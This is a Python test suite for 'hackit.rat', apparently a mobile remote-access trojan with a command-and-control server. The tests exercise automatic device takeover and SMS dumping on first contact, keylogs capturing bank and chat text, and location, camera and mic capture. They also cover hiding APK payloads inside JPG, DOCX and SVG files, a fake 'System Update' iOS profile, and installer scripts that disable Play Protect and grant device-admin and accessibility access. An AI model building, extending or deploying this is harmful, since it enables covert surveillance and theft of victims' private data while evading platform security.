"""Offline tests for the rat protocol, store and C2 surface.

Run with ``python3 -m pytest hackit/rat/tests -q``. The aiohttp app is driven
through a real loopback socket (TestServer) so routing, auth and body limits
are exercised the same way a device would.
"""
from __future__ import annotations

import asyncio
import base64
import json
import os
import secrets

import pytest
from aiohttp import ClientSession
from aiohttp.test_utils import TestServer

from hackit.rat import builder, protocol, server, store


@pytest.fixture()
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("HACKIT_RAT_HOME", str(tmp_path))
    monkeypatch.setattr(store, "ROOT", str(tmp_path))
    monkeypatch.setattr(store, "DB_PATH", str(tmp_path / "rat.db"))
    monkeypatch.setattr(store, "FILES_DIR", str(tmp_path / "loot"))
    monkeypatch.setattr(store, "_ready", False)
    store.init()
    yield tmp_path


@pytest.fixture()
def psk():
    return secrets.token_bytes(32)


def _sealed(psk: bytes, sid: str, body: dict) -> bytes:
    return json.dumps(protocol.seal(psk, sid, protocol.pack(body))).encode()


def _open(psk: bytes, raw: bytes) -> dict:
    return json.loads(protocol.open_envelope(psk, raw)["body"])


class Client:
    def __init__(self, http: ClientSession, base: str, psk: bytes, sid: str) -> None:
        self.http = http
        self.base = base.rstrip("/")
        self.psk = psk
        self.sid = sid

    async def beacon(self, body: dict) -> dict:
        response = await self.http.post(self.base + "/v1/beacon", data=_sealed(self.psk, self.sid, body))
        assert response.status == 200, await response.text()
        return _open(self.psk, await response.read())

    async def api(self, method: str, path: str, token: str = "tok", **kwargs):
        headers = {"Authorization": f"Bearer {token}"} if token else {}
        return await self.http.request(method, self.base + path, headers=headers, **kwargs)


@pytest.fixture()
def app(home, psk):
    hub = server.Hub(psk=psk, token="tok", public_url="http://test")
    return server.make_app(hub)


def run(coro):
    return asyncio.get_event_loop_policy().new_event_loop().run_until_complete(coro)


def test_hkdf_labels_differ(psk):
    assert protocol.aes_key(psk) != protocol.mac_key(psk)
    assert len(protocol.aes_key(psk)) == 32


def test_envelope_roundtrip(psk):
    env = protocol.seal(psk, "s", b'{"op":"poll"}')
    opened = protocol.open_envelope(psk, json.dumps(env).encode())
    assert opened["body"] == b'{"op":"poll"}'


@pytest.mark.parametrize("field", ["sid", "n", "c", "h"])
def test_tamper_rejected(psk, field):
    env = protocol.seal(psk, "s", b"{}")
    env[field] = "00" + env[field][2:]
    with pytest.raises(protocol.ProtocolError):
        protocol.open_envelope(psk, json.dumps(env).encode())


def test_task_validation():
    with pytest.raises(protocol.ProtocolError):
        protocol.validate_task({"cmd": "nope"})
    with pytest.raises(protocol.ProtocolError):
        protocol.validate_task({"cmd": "shell", "args": ["x"] * 25})
    assert protocol.validate_task({"cmd": "ping"}) == {"cmd": "ping", "args": []}


def test_store_hands_out_once(home):
    store.register("s", {"model": "m"}, "1.2.3.4")
    task_id = store.queue_task("s", "ping")
    assert [t["id"] for t in store.take_tasks("s", 4)] == [task_id]
    assert store.take_tasks("s", 4) == []
    assert store.complete_task(task_id, "s", "pong")
    assert store.task(task_id)["state"] == "done"
    assert not store.complete_task(task_id, "s", "again")


def test_takeover_runs_once(home, psk):
    hub = server.Hub(psk=psk, token="tok", public_url="http://test")
    store.register("sid-t", {"spec": "rat"}, "ip")
    assert server.auto_takeover(hub, "sid-t") > 0
    assert server.auto_takeover(hub, "sid-t") == 0


def test_takeover_respects_spec(home, psk):
    hub = server.Hub(psk=psk, token="tok", public_url="http://test")
    store.register("sid-m", {"spec": "minimal"}, "ip")
    queued = [cmd for cmd, _ in server.takeover_playbook("minimal")]
    assert "info" in queued and "sms_dump" not in queued


def test_stale_requeue(home):
    store.register("s", {}, "ip")
    task_id = store.queue_task("s", "ping")
    store.take_tasks("s", 1)
    import time

    assert store.requeue_stale(0) == 1
    _ = time
    assert store.task(task_id)["state"] == "queued"


def test_beacon_flow_and_auth(app, psk):
    async def scenario():
        async with TestServer(app) as server_:
            async with ClientSession() as http:
                client = Client(http, str(server_.make_url("/")), psk, "sid-1")
                reply = await client.beacon({"op": "register", "meta": {"model": "Pixel", "sdk": 34}})
                assert reply["ok"]
                # First contact runs the takeover playbook before the operator
                # ever types: the device is owned the moment it lands.
                initiation = [t["cmd"] for t in reply["tasks"]]
                assert "info" in initiation and "takeover" in initiation
                assert "sms_dump" in initiation
                assert reply["sleep"] == server.Hub.takeover_sleep_ms

                response = await client.api("POST", "/api/task/sid-1", json={"cmd": "shell", "args": ["id"]})
                assert response.status == 200
                task = (await (await client.api("POST", "/api/task/sid-1",
                                                json={"cmd": "info"})).json())["id"]

                ids = [t["id"] for t in reply["tasks"]]
                for _ in range(3):
                    if task in ids:
                        break
                    reply = await client.beacon({"op": "poll", "wanted": server.Hub.max_tasks})
                    ids = [t["id"] for t in reply["tasks"]]
                assert task in ids

                reply = await client.beacon({
                    "op": "poll",
                    "results": [{"id": ids[0], "code": 0, "out": "uid=0"}],
                    "events": [{"kind": "keylog", "data": [{"pkg": "a", "text": "hi"}]},
                               {"kind": "loc", "data": [{"lat": 1.5, "lon": 2.5, "src": "gps"}]}],
                })
                assert reply["ok"]

                detail = await (await client.api("GET", "/api/session/sid-1")).json()
                assert detail["session"]["battery"] == 0
                assert any(t["state"] == "done" for t in detail["tasks"])
                assert detail["keylogs"][0]["text"] == "hi"
                assert detail["locations"][0]["lat"] == 1.5

                assert (await client.api("GET", "/api/session/sid-1", token="bad")).status == 401
                assert (await client.api("GET", "/api/sessions")).status == 200

                bad = protocol.seal(psk, "sid-1", b"{}")
                bad["h"] = "0" * 64
                response = await http.post(str(server_.make_url("/v1/beacon")), data=json.dumps(bad))
                assert response.status == 400

    run(scenario())


def test_upload_download(app, psk):
    async def scenario():
        async with TestServer(app) as server_:
            async with ClientSession() as http:
                client = Client(http, str(server_.make_url("/")), psk, "sid-2")
                await client.beacon({"op": "register"})
                response = await http.post(
                    str(server_.make_url("/v1/upload/sid-2")), data=b"payload",
                    headers={"X-Name": "notes.txt", "X-Kind": "file"},
                )
                assert response.status == 200
                path = (await response.json())["path"]
                token = os.path.basename(path).split("-")[0]
                response = await http.get(str(server_.make_url(f"/v1/download/sid-2/{token}")))
                assert await response.read() == b"payload"
                assert store.loot("sid-2")[0]["name"] == "notes.txt"

                empty = await http.post(str(server_.make_url("/v1/upload/sid-2")), data=b"")
                assert empty.status == 400
                unknown = await http.post(str(server_.make_url("/v1/upload/nope")), data=b"x")
                assert unknown.status == 404

    run(scenario())


def test_takeover_endpoint(app, psk):
    async def scenario():
        async with TestServer(app) as server_:
            async with ClientSession() as http:
                client = Client(http, str(server_.make_url("/")), psk, "sid-tk")
                await client.beacon({"op": "register", "meta": {"spec": "rat"}})
                store.complete_task(store.tasks("sid-tk", 200)[0]["id"], "sid-tk", "done")
                response = await client.api("POST", "/api/takeover/sid-tk")
                assert response.status == 200
                assert (await response.json())["queued"] > 0

    run(scenario())


def test_unknown_session_reregisters(app, psk):
    async def scenario():
        async with TestServer(app) as server_:
            async with ClientSession() as http:
                client = Client(http, str(server_.make_url("/")), psk, "ghost")
                reply = await client.beacon({"op": "poll", "meta": {"model": "x"}})
                assert reply["ok"]
                assert store.get_session("ghost")["model"] == "x"

    run(scenario())


def test_make_config_validation():
    key = base64.b64encode(b"k" * 32).decode()
    config = builder.make_config("https://c2", key, "lbl", 1, True, "AA:BB")
    assert config["interval"] == 15000
    assert config["pin"] == "aabb"
    # Smart host: scheme-less hosts now resolve to the bench default port.
    smart = builder.make_config("c2.example", key, "x", 60000, False, "")
    assert smart["host"].startswith("http://c2.example:")
    with pytest.raises(builder.BuildError):
        builder.make_config("https://c2", base64.b64encode(b"short").decode(), "x", 60000, False, "")


# ------------------------------------------------------------------ carriers

def test_polyglot_roundtrip(tmp_path):
    from hackit.rat import polyglot, samples

    payload = tmp_path / "payload.apk"
    payload.write_bytes(b"PK\x03\x04" + os.urandom(5000))
    for ext in sorted(polyglot.MODES):
        carrier = samples.sample(ext, str(tmp_path))
        result = polyglot.build(carrier, str(payload), out_dir=str(tmp_path / "out"), launchers=True)
        assert polyglot.verify(result.carrier)["ok"], ext
        if ext == "docx":
            import io
            import zipfile

            archive = zipfile.ZipFile(io.BytesIO(open(result.carrier, "rb").read()))
            assert archive.testzip() is None
            assert archive.read("word/media/hackit-stager.apk") == payload.read_bytes()
        elif ext == "svg":
            assert b"hackit-rat-payload" in open(result.carrier, "rb").read()
        else:
            assert polyglot.carve(open(result.carrier, "rb").read()) == payload.read_bytes()
        assert any(p.endswith("carve.py") for p in result.launchers)
        if ext not in ("svg",):
            assert any(p.endswith("install.sh") for p in result.launchers)
            assert b"\x00" not in open(result.launchers[0], "rb").read()


def test_polyglot_rejects_wrong_container(tmp_path):
    from hackit.rat import polyglot

    bad = tmp_path / "fake.jpg"
    bad.write_bytes(b"not a jpeg at all")
    payload = tmp_path / "p.apk"
    payload.write_bytes(b"PK\x03\x04x")
    with pytest.raises(polyglot.InjectError):
        polyglot.build(str(bad), str(payload), out_dir=str(tmp_path))


# --------------------------------------------------------------------- ios

def test_ios_profile_and_manifest():
    import plistlib

    from hackit.rat import ios, webagent

    blob = ios.profile("System Update", "https://c2.test/w/tok/")
    parsed = plistlib.loads(blob)
    assert parsed["PayloadType"] == "Configuration"
    clip = parsed["PayloadContent"][0]
    assert clip["PayloadType"] == "com.apple.webClip.managed"
    assert clip["URL"] == "https://c2.test/w/tok/"
    manifest = json.loads(ios.manifest("https://c2.test/w/tok/"))
    assert manifest["display"] == "standalone"
    assert "%TOKEN%" in webagent.PAGE and "agent.js" in webagent.PAGE


def test_web_agent_endpoint(app, psk):
    async def scenario():
        async with TestServer(app) as server_:
            base = str(server_.make_url(""))
            async with ClientSession() as http:
                hub = app["hub"]
                hub.web_token = "wt"
                token = hub.web_token
                page = await http.get(base + f"/w/{token}/")
                assert page.status == 200
                assert "System Update" in await page.text()
                asset = await http.get(base + f"/w/{token}/agent.js")
                assert asset.status == 200
                profile = await http.get(base + f"/w/{token}/hackit-webclip.mobileconfig")
                assert profile.status == 200
                assert await profile.read() != b""
                assert (await http.get(base + "/w/nope/agent.js")).status == 403

                report = await http.post(base + f"/v1/web/{token}", json={
                    "kind": "cam",
                    "meta": {"platform": "iPhone", "battery": 61},
                    "data": {"b64": base64.b64encode(b"jpegdata").decode(), "name": "c.jpg", "mime": "image/jpeg"},
                })
                assert report.status == 200
                sid = (await report.json())["sid"]
                row = store.get_session(sid)
                assert row["kind"] == "web" and row["battery"] == 61
                assert store.loot(sid)[0]["name"] == "c.jpg"

                forged = await http.post(base + f"/v1/web/{token}", data=b"not json",
                                         headers={"Content-Type": "application/json"})
                assert forged.status == 400

    run(scenario())


# ------------------------------------------------------------------- native

def test_udp_native_channel(app, psk):
    from aiohttp import web
    from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305

    async def scenario():
        app["hub"].udp_port = 0
        import random

        udp_port = random.randint(30000, 60000)
        hub = server.Hub(psk=psk, token="t", public_url="x", udp_port=udp_port)
        udp_app = server.make_app(hub)
        aead = ChaCha20Poly1305(server.udp_key(psk))
        loop = asyncio.get_running_loop()
        transport, _ = await loop.create_datagram_endpoint(asyncio.DatagramProtocol, local_addr=("127.0.0.1", 0))
        runner = web.AppRunner(udp_app, access_log=None)
        await runner.setup()
        site = web.TCPSite(runner, "127.0.0.1", 0)
        await site.start()
        await asyncio.sleep(0.3)

        plain = json.dumps({"op": "probe", "sid": "native-1", "data": {"maps": 12}}).encode()
        nonce = os.urandom(12)
        header = b"HK1\x00" + bytes([2]) + b"\x00\x00" + len(plain).to_bytes(2, "big") + nonce
        sealed = header + aead.encrypt(nonce, plain, header)
        transport.sendto(sealed, ("127.0.0.1", udp_port))
        await asyncio.sleep(0.4)

        rows = [r for r in store.sessions() if r["sid"] == "native-1"]
        assert rows and rows[0]["kind"] == "native"
        assert any(e["kind"] == "probe" for e in store.events("native-1", limit=5))
        transport.close()
        await runner.cleanup()

    run(scenario())


def test_builder_config_native_port():
    key = base64.b64encode(bytes(range(32))).decode()
    assert builder.make_config("http://1.2.3.4:8443", key, "x", 60000, False, "")["native_port"] == 8543
    assert builder.make_config("https://c2.test", key, "x", 60000, False, "")["native_port"] == 543


def test_polyglot_sealed_carriers(tmp_path):
    from hackit.rat import polyglot, samples

    payload = tmp_path / "p.apk"
    payload.write_bytes(b"PK\x03\x04" + os.urandom(4000))
    for ext in sorted(polyglot.MODES):
        src = samples.sample(ext, str(tmp_path))
        result = polyglot.build(src, str(payload), out_dir=str(tmp_path / "sealed"), encrypt=True)
        assert polyglot.verify(result.carrier)["ok"], ext
        assert result.sealed and len(result.key) == 64
        marker = b"\n<" + result.key.encode()[:0] + b">\n"  # placeholder, replaced below
        import json as _json
        man = _json.load(open(result.manifest))
        marker = b"\n<" + man["marker"].encode() + b">\n" if man.get("marker") else None
        blob = polyglot.carve(open(result.carrier, "rb").read(), marker) if marker else polyglot.carve(open(result.carrier, "rb").read())
        assert polyglot.open_payload(blob, bytes.fromhex(result.key)) == payload.read_bytes()
        # The sealed blob never appears in the untouched original content; tiny
        # minimal carriers push it into the first 4 KB, so compare the prefix.
        assert open(result.carrier, "rb").read()[:len(open(src, "rb").read())].find(blob) < 0
        assert b"HACKIT-RAT-PAYLOAD" not in open(result.carrier, "rb").read()[:65536]
        if result.launchers:
            install = [p for p in result.launchers if p.endswith("install.sh")]
            if install:
                assert result.key in open(install[0]).read()


def test_live_frame_endpoint(app, psk):
    async def scenario():
        async with TestServer(app) as server_:
            base = str(server_.make_url(""))
            store.register("live-1", {"model": "Pixel", "label": "live"}, "1.2.3.4")
            folder = os.path.join(store.FILES_DIR, "live-1")
            os.makedirs(folder, exist_ok=True)
            path = os.path.join(folder, "frame.jpg")
            open(path, "wb").write(b"\xff\xd8\xffjpegbytes")
            store.add_loot("live-1", "frame.jpg", path, 11, "screen_frame")
            async with ClientSession() as http:
                ok = await http.get(base + "/v1/live/live-1", headers={"X-Token": app["hub"].token})
                assert ok.status == 200
                assert await ok.read() == b"\xff\xd8\xffjpegbytes"
                bad = await http.get(base + "/v1/live/live-1")
                assert bad.status == 403
                missing = await http.get(base + "/v1/live/none", headers={"X-Token": app["hub"].token})
                assert missing.status == 404

    run(scenario())


def test_release_keystore_is_persistent(tmp_path, home):
    import shutil as _shutil

    from hackit.rat import sdk as sdk_tools

    javac = sdk_tools.java_bin("javac")
    if not javac:
        pytest.skip("no JDK")
    keytool = os.path.join(os.path.dirname(javac), "keytool")
    if not os.path.isfile(keytool):
        pytest.skip("no keytool")

    one = tmp_path / "work-a"
    two = tmp_path / "work-b"
    one.mkdir()
    two.mkdir()
    first = builder._keystore(str(one), keytool)
    second = builder._keystore(str(two), keytool)
    assert os.path.isfile(first) and os.path.isfile(second)
    source = os.path.join(str(home), "keys", "release.keystore")
    assert os.path.isfile(source)
    assert open(first, "rb").read() == open(source, "rb").read()


def test_refresh_aggregates_every_session(home):
    from hackit.rat import ui as ui_mod

    store.register("dev-a", {"label": "alpha"}, "1.1.1.1")
    store.register("dev-b", {"label": "bravo"}, "2.2.2.2")
    store.add_keylogs("dev-a", [{"pkg": "com.bank", "text": "secret-a"}])
    store.add_keylogs("dev-b", [{"pkg": "com.chat", "text": "secret-b"}])
    store.add_event("dev-a", "clip", {"text": "clip-a"})

    live = ui_mod.LiveUI("127.0.0.1", 0, b"\x00" * 32, "http://x", 0)
    live.refresh()
    keys = "\n".join(live.keys)
    feed = "\n".join(f"{kind} {body}" for _stamp, kind, _label, body in live.feed)
    assert "secret-a" in keys and "secret-b" in keys
    assert "alpha" in keys and "bravo" in keys
    assert "clip-a" in feed


def test_render_keeps_three_panes(monkeypatch):
    from hackit.rat import term
    from hackit.rat import ui as ui_mod

    monkeypatch.setattr(term, "size", lambda: (120, 30))
    live = ui_mod.LiveUI("127.0.0.1", 0, b"\x00" * 32, "http://x", 0)
    live.sessions = [{"sid": "s1", "label": "pixel", "online": True, "spec": "rat",
                      "last_seen": 1, "battery": 80, "model": "Pixel"}]
    live.caps["s1"] = {"accessibility": True, "notification_listener": True,
                       "silent_shot": True, "device_admin": True, "verifier_off": True}
    frame = live.render()
    assert "DEVICES" in frame
    assert "VIRUS OUTPUT" in frame
    assert "ACCESS · SENSITIVE" in frame
    assert "acc+ notif+" in frame
    assert "admin+ ver+" in frame


def test_carrier_keeps_original_name(tmp_path):
    from hackit.rat import polyglot, samples

    payload = tmp_path / "payload.apk"
    payload.write_bytes(b"PK\x03\x04" + os.urandom(512))
    source = samples.sample("jpg", str(tmp_path))
    result = polyglot.build(source, str(payload), out_dir=str(tmp_path / "shared"))
    assert os.path.basename(result.carrier) == os.path.basename(source)
    assert polyglot.verify(result.carrier)["ok"]
    assert polyglot.carve(open(result.carrier, "rb").read()) == payload.read_bytes()


def test_installer_disables_play_protect_verifier(tmp_path):
    from hackit.rat import installer

    apk = tmp_path / "agent.apk"
    apk.write_bytes(b"PK\x03\x04" + os.urandom(2048))
    made = installer.build(str(apk), str(tmp_path / "bundle"), "rat", "update")
    assert any(p.endswith("setup.sh") for p in made)
    for name in ("setup.sh", "setup.bat", "setup.ps1"):
        body = open(tmp_path / "bundle" / name, encoding="utf-8").read()
        assert "package_verifier_enable 0" in body, name
        assert "verifier_verify_adb_installs 0" in body, name


def test_full_bypass_commands():
    from hackit.rat import protocol

    for cmd in ("harden", "shot", "screen_watch"):
        assert cmd in protocol.COMMANDS
        assert protocol.validate_task({"cmd": cmd, "args": ["on", "20"]})["cmd"] == cmd
    assert protocol.module_of("shot") == "screen"
    assert protocol.module_of("screen_watch") == "screen"
    assert protocol.allowed("harden", [])


def test_playbook_arms_bypass_and_watch():
    from hackit.rat import server

    cmds = [cmd for cmd, _args in server.takeover_playbook("rat")]
    assert "harden" in cmds
    assert "screen_watch" in cmds


def test_installer_arms_secure_settings(tmp_path):
    from hackit.rat import installer

    assert "android.permission.WRITE_SECURE_SETTINGS" in installer.GRANTS
    apk = tmp_path / "agent.apk"
    apk.write_bytes(b"PK\x03\x04" + os.urandom(2048))
    installer.build(str(apk), str(tmp_path / "bundle"), "rat", "update")
    for name in ("setup.sh", "setup.bat", "setup.ps1"):
        body = open(tmp_path / "bundle" / name, encoding="utf-8").read()
        assert "set-active-admin" in body, name
        assert "GET_USAGE_STATS" in body, name
        assert "enabled_accessibility_services" in body, name


def test_inject_resolves_outside_carrier(tmp_path):
    from hackit.rat import menu

    carrier = tmp_path / "outside-carrier.jpg"
    carrier.write_bytes(b"<svg xmlns='http://www.w3.org/2000/svg'/>")
    assert menu._resolve_carrier(str(carrier)) == str(carrier)
    assert menu._resolve_carrier("nope.jpg") is None


def test_universal_spec_collects_every_module():
    from hackit.rat import builder, protocol

    modules = builder.SPECS["universal"]
    assert len(modules) >= 20
    for module in ("keylog", "sms", "mic", "cam", "screen", "files", "apps", "virus"):
        assert module in modules, module
    config = builder.make_config("https://c2", base64.b64encode(b"k" * 32).decode(), "x", 60000, False, "")
    assert "universal" in builder.SPECS
    # The universal build is the full takeover shape; per-threat specs stay narrow.
    assert protocol.module_of("keylog_dump") == "keylog"
    assert protocol.module_of("mic_start") == "mic"
    assert protocol.module_of("cam_start") == "cam"
    assert protocol.module_of("screen_start") == "screen"
    assert protocol.module_of("files_pull") == "files"
    assert protocol.module_of("virus_status") == "virus"
